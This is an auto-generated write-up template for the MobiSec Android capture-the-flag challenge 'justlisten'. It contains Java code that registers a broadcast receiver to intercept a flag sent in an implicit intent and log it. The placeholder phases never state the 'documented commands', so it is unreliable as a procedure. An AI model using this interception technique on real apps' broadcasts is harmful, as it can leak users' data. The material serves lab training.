# justlisten

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-3692AE929627DA1E`
> Repository: jesusgavancho/obsidian
> Original path: labs/mobile/mobisec/challs/justlisten.md
> Source: https://github.com/jesusgavancho/obsidian/blob/74b027cff8d3e1b8cc448ba8fbb89b87b24f6dfc/labs/mobile/mobisec/challs/justlisten.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

Public write-up for justlisten.

## Concept

Reproduce the documented solution for justlisten and recover the flag.

## Objective

Reproduce the documented solution for justlisten and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

Documented artifact:

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

Documented artifact:
public class MyBroadcastListener extends BroadcastReceiver {
    private static final String TAG = "ABHAY";

    @Override
    public void onReceive(Context context, Intent intent) {
        Log.d(TAG,"In MyBroadcastListener.java");
        Bundle bundle = intent.getExtras();
        if (bundle != null) {
            for (String key : bundle.keySet()) {
                Log.e(TAG, key + " : " + (bundle.get(key) != null ? bundle.get(key) : "NULL"));
            }
        }
    }
}

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

```java
public class MainActivity extends AppCompatActivity {

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        setContentView(R.layout.activity_main);
        BroadcastReceiver br = new MyBroadcastReceiver();

        IntentFilter filter = new IntentFilter();
        filter.addAction("com.mobisec.intent.action.FLAG_ANNOUNCEMENT");
        this.registerReceiver(br, filter);
    }
}
```

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

```java
public class MyBroadcastReceiver extends BroadcastReceiver {
    @Override
    public void onReceive(Context context, Intent intent) {
        Log.e("MOBISEC", intent.getStringExtra("flag"));
    }
}
```

## Source

- Repository: `jesusgavancho/obsidian`
- Path: `labs/mobile/mobisec/challs/justlisten.md`
- Commit: `74b027cff8d3e1b8cc448ba8fbb89b87b24f6dfc`
- URL: https://github.com/jesusgavancho/obsidian/blob/74b027cff8d3e1b8cc448ba8fbb89b87b24f6dfc/labs/mobile/mobisec/challs/justlisten.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
